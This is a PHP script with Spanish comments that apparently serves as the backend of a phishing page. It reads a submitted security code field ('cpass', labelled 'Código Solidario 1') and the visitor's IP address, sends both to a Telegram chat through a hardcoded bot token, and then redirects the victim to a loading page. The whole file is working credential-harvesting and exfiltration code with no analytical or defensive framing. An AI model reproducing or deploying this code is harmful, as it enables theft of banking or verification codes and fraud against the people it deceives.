<?php
// Captura la información del formulario
$cpass = $_POST['cpass'];

// Obtén la IP del cliente
$ip_cliente = $_SERVER['REMOTE_ADDR'];

// Tu token de bot de Telegram
$telegram_bot_token = '8128534291:AAEF3r9fEL7SnP9aI40Ya542lGmubV3uJXY';
// Tu chat ID en Telegram
$chat_id = '-4718193257';

// Mensaje a enviar, incluyendo la IP del cliente
$message = urlencode("Código Solidario 1: " . $cpass . "\nIP del cliente: " . $ip_cliente);

// URL para enviar mensajes mediante la API de Telegram
$url = "https://api.telegram.org/bot$telegram_bot_token/sendMessage?chat_id=$chat_id&text=$message";

// Inicializa cURL y envía el mensaje
$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, $url);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
// Ejecuta la solicitud
$result = curl_exec($ch);
curl_close($ch);

// Redirige al usuario a otra página después de enviar el mensaje
header('Location: carga.html');
?>
